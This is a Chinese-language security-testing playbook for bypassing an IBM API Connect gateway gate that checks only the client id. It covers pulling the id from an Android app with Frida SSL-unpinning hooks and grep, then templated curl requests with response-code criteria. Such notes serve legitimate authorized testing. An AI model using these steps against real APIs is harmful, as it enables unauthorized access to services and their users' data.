# IBM API Connect 数据面「只校验 client id」客户端门穿透

## 1. 结论 / 适用面

IBM API Connect（DataPower）数据面对每个 operation 常挂 M2M 客户端门，缺凭据时统一返回：

```
HTTP/1.1 401 Unauthorized   (96B)
{"httpCode":"401","httpMessage":"Unauthorized","moreInformation":"Invalid client id or secret."}
```

但存在**只校验 `X-IBM-Client-Id`、不校验 `X-IBM-Client-Secret`** 的部署。此时一个客户端持有的 client id（通常随 App 每个请求明文发送）就是唯一门禁凭据；拿到它即可匿名穿过客户端门，进入 BFF 实现层。

判据三态：

| 现象 | 含义 |
|---|---|
| 401 / 96B `Invalid client id or secret.`（sha256 固定） | 未过客户端门：没带 id、id 无效、或路径不存在 |
| 406 / 211B `No están completos todos los headers requeridos` | **已过客户端门**，只是缺渠道/设备头 |
| 200 + 业务 JSON | 过门并进入实现层 |

> 注意：96B 有两种文案。`Invalid client id or secret.` = API 存在但门拒绝；`API not found for requested URI` = 该 base path/API 不存在。别把后者当成门拒绝。

## 2. 前置

- 目标：`https://<API_HOST>/<org>/<catalog>/public/<basepath>/...`，公网可达，TLS 由 APIC 终结。
- 一个有效 `X-IBM-Client-Id`（uuid4 形态）。获取方式优先级：
  1. **运行时抓包（最可靠）**：本机 AVD（android-30 镜像）+ `emulator -http-proxy 127.0.0.1:8080`；frida 注入去 SSL pin（TrustManagerImpl / OkHttp CertificatePinner / Flutter 需专用 unpin），mitmdump 抓包；App 的每个请求头里直接可见。
  2. `strings -a apk_x/lib/*/libapp.so | grep -iE 'ibm|client'`（Flutter 未加固）。
  3. 未加固 APK 的 dex/资源里 grep uuid4 形态字符串。
- **不需要** client secret、账号、口令、Cookie。
- curl 一定加 `--noproxy '*'`；请求间隔 ≥4s；只做只读 GET。

## 3. 四步验证（正负对照）

### 3.1 负控：无 client id

```bash
curl -sS --noproxy '*' -i \
  'https://<API_HOST>/<org>/<catalog>/public/<basepath>/<endpoint>' \
  -H 'accept: application/json'
# 期望 401 / 96B
# {"httpCode":"401","httpMessage":"Unauthorized","moreInformation":"Invalid client id or secret."}
```

记下 body 的 sha256 作为基准（本例 `fa10917c…`）。

### 3.2 正控：伪造 uuid4

```bash
curl -sS --noproxy '*' -i \
  'https://<API_HOST>/<org>/<catalog>/public/<basepath>/<endpoint>' \
  -H 'x-ibm-client-id: 00000000-0000-0000-0000-000000000000'
# 期望 401 / 96B，且 sha256 与 3.1 完全相同
```

相同 sha 才能排除「任意 id 都放行」。

### 3.3 真实 id + 最小头

```bash
curl -sS --noproxy '*' -i \
  'https://<API_HOST>/<org>/<catalog>/public/<basepath>/<endpoint>' \
  -H 'x-ibm-client-id: <VALID_CLIENT_ID>'
# 期望 406 / 211B：「No están completos todos los headers requeridos」
```

状态从 401 变成 406 即证明**已穿过客户端门**。

### 3.4 真实 id + 全量 App 头

```bash
curl -sS --noproxy '*' -i \
  'https://<API_HOST>/<org>/<catalog>/public/<basepath>/<endpoint>' \
  -H 'user-agent: Dart/3.3 (dart:io)' \
  -H 'x-ibm-client-id: <VALID_CLIENT_ID>' \
  -H 'x-canal: MOBI' \
  -H 'app-version: <APP_VER>' \
  -H 'operative-system-arq: android' \
  -H 'accept: application/json' \
  -H 'content-type: application/json; charset=utf-8' \
  -H 'authorization: Bearer null' \
  -H 'x-usuario: <USUARIO>'
# 期望 200 + 业务响应，例如 {"version_valida": false}
```

（若接口还要求设备绑定的 body 头，按抓包原样补 `dispositivo: {"id":"...","nombre":"...","modelo":"...","so":"Android","version":"..."}`。）

## 4. 常见失败原因

1. **本机走代理** → 拿到代理/网关的错误页，出现假 200 或假 401。所有请求加 `--noproxy '*'`（Python 用 `trust_env=False`）。
2. **只带 id 就期待 200** → 得到 406「headers requeridos」。说明门已过，但该 API 还要求渠道头；按 App 抓包补齐。
3. **用了过期/别的渠道的 id** → 回到 401 / 96B。
4. **路径或 catalogue 写错** → 96B，但文案是 `API not found for requested URI`，与门拒绝区分。
5. **Flutter App 抓不到包** → 只解了 TrustManager 不够，Flutter 用 BoringSSL 需专门 unpin（frida 脚本 hook `ssl_verify_cert_chain`/`SSL_get_verify_result`），否则请求失败看不到头。

## 5. 边界

拿到 200 只证明「穿过网关客户端门、可访问移动渠道 BFF」。是否构成业务越权要逐个接口再验：多数接口仍需 `authorization: Bearer <用户 token>`（本例 App 未登录时发 `Bearer null`），补 client id 只是补齐了渠道门禁这一层。不要把 200 直接当越权。